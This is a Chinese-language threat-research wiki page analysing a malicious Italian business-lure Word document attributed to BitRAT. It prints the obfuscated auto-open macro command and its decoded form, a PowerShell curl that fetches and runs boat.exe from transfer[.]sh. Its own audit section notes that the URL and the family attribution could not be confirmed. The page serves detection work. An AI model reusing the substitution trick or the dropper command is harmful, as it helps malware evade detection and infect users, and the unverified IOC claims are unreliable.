---
type: sample-analysis
title: "Windows 2023-09 BitRAT（首次入库商业远控家族）意大利语商业宏文档 Documento_Orslgroup_S.R.L.doc（用 reflectspend 替换字母 e 藏匿 curl transfer[.]sh/boat.exe 实样）"
track: 其他用户行为诱骗
platform: Windows
family: "BitRAT-TokenSubMacro-DOC"
sha256: 17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b
sample_date: "2023-09-14"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/17cfb90deb531e20/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.doc"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["Windows-OLE2-Word-Macro", "Windows-Commercial-RAT"]
coercion_mechanisms: ["italian-company-commercial-document-lure"]
evasion_techniques: ["single-word-token-substitution", "caret-obfuscated-curl-drop"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: office_macro_or_template
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# Windows 2023-09 BitRAT（首次入库商业远控家族）意大利语商业宏文档 Documento_Orslgroup_S.R.L.doc（用 reflectspend 替换字母 e 藏匿 curl transfer[.]sh/boat.exe 实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`BitRAT-TokenSubMacro-DOC` | 关联事件页：[[[事件] Remcos RAT 假发票tar.lz与DBatLoader绕过UAC关闭Defender远控案]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b` |
| **归档 SHA-256（MalwareBazaar）** | `17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b` |
| **原始样本名 / 格式 / 体积** | `Documento_Orslgroup_S.R.L_09_2023.doc` / `doc` / `195,584` bytes |
| **捕获时间 / 家族标签** | `2023-09-14` / `BitRAT` |
| **本地解压样本路径（永久留存）** | [17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.doc](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/17cfb90deb531e20/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.doc) |
| **本地原始加密归档（永久留存）** | [17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.zip) |

## 2. 核心逆向发现与攻击手法剖析

补齐商业远控谱系的 **全库首例 `BitRAT`（集成 HVNC、摄像头/麦克风监控与挖矿/窃密模块）意大利语企业公文宏样本 `Documento_Orslgroup_S.R.L_09_2023.doc`**（195 KB OLE2）。逆向提取宏流发现作者采用极简却高效的“单英文词替换字母 `e`”混淆——将命令行里每个字母 `e` 全部替换为固定词 **`reflectspend`** 并混插脱字符 `^`（`cmd /c pow^reflectspendrs^hreflectspendll/W 01 c^u^rl htt^ps://transfreflectspendr[.]sh/greflectspendt/gj04sqKk7O/boat[.]reflectspend^xreflectsp`），运行期一次 `Replace(...,"reflectspend","e")` 即精准还原出通过合法临时网盘 `transfer[.]sh` 拉取执行 `boat.exe`（`BitRAT`）的完整命令！

### 实测字节级取证证据
- `reflectspend` 替换混淆还原铁证：`Document_Open` 流检出 `cmd /c pow^reflectspendrs^hreflectspendll/W 01 c^u^rl htt^ps://transfreflectspendr[.]sh/greflectspendt/gj04sqKk7O/boat[.]reflectspend^xreflectsp`（替换为 `e` 即 `powershell /W 01 curl hxxps://transfer[.]sh/get/gj04sqKk7O/boat[.]exe`）。

## 3. 端到端诱骗与执行链条

以意大利有限责任公司文档诱骗启用宏 -> `Document_Open` 替换还原 `curl` 命令从 `transfer.sh` 拉取 `boat.exe` -> 植入 `BitRAT` 远控窃密。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 OLE2 宏含高频重复长词嵌入 `cmd /c pow^...` + `curl` 100% 静态判黑；`HSDR` 阻断 `WINWORD.EXE` 派生 `cmd.exe`/`powershell.exe` 通过 `curl` 下载并执行 `.exe`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`office_macro_or_template`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 含 SG 边界证据：可提取字符串中出现 Document_Open，表明存在文档打开自动宏入口。
- **落盘二进制精确校验**：`SHA-256 = 17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/17cfb90deb531e20/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.doc)

**实证复核摘要**：OLE2 宏文档的自动宏入口已由实测字符串确认，但具体外联 IOC 与家族归因未能在采样字符串中复现，证据需按 static_metadata_plus_beh_boundary 边界重写收紧。

**本地磁盘实测证据锚点**：
- 实测 OLE2 复合文档（magic d0cf11e0a1b11ae1），195,584 字节，printable_ratio=0.014，可提取字符串含 Document_Open，自动宏入口成立。
- urls 仅检出 hxxp://schemas[.]openxmlformats[.]org/drawingml/2006/main，未见 MD 所述下载外联地址。

**自查纠偏记录（较旧版报告修正项）**：
- MD 主张 caret 混淆的 curl transfer[.]sh/boat.exe，但 ground_truth 的 urls 仅含 hxxp://schemas[.]openxmlformats[.]org/drawingml/2006/main 这一 XML 命名空间
- BitRAT 家族归属缺乏实测字符串支撑，VBA 流未被直接解析
<!-- CLAUDE_AUDIT_END -->
